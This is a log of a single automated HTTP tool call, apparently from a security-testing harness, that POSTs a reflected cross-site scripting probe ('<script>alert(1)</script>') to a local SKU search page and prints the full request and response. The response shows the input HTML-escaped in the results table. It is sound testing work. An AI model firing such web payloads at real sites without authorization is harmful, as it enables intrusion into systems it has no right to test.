# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-5
- **Identifier**: test_sku_search_reflected_xss_
- **Call ID**: 3EycMs30NuBPY72ibaAmIZOv9cU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: search=<script>alert(1)</script>
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (285 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 32

search=<script>alert(1)</script>
[info] remote 127.0.0.1:8081 is open
[info] dns: 229ns, connect: 760.074µs, server: 28.910077ms, total: 30.866608ms
[info] response: HTTP/1.1 200 OK (body size: 2259)
[info] request packet [size:285] saved to /home/djx/yakit-projects/temp/http-request-3923317975.txt
[info] response packet [size:2458] saved to /home/djx/yakit-projects/temp/http-response-958857462.txt
[info] response packet (2458 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:03:24 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 2259

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
            <h2>Search Results</h2>
        <table border="1">
            <thead>
                <tr>
                    <th>ID</th>
                    <th>SKU</th>
                    <th>Name</th>
                    <th>Description</th>
                    <th>Details</th>
                    <th>Actions</th>
                </tr>
            </thead>
            <tbody>
                                    <tr>
                        <td>38</td>
                        <td>&lt;script&gt;alert(1)&lt;/script&gt;</td>
                        <td>test</td>
                        <td>test</td>
                        <td><a href="sku_product_detail.php?id=38">Details</a></td>
                        <td>
                            <form method="post" action="sku_delete.php" style="display:inline;">
                                <input type="hidden" name="id" value="38">
                                <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                            </form>
                        </td>
                    </tr>
                                    <tr>
                        <td>43</td>
                        <td>&lt;script&gt;alert(1)&lt;/script&gt;</td>
                        <td>test</td>
                        <td>test</td>
                        <td><a href="sku_product_detail.php?id=43">Details</a></td>
                        <td>
                            <form method="post" action="sku_delete.php" style="display:inline;">
                                <input type="hidden" name="id" value="43">
                                <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                            </form>
                        </td>
                    </tr>
                            </tbody>
        </table>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
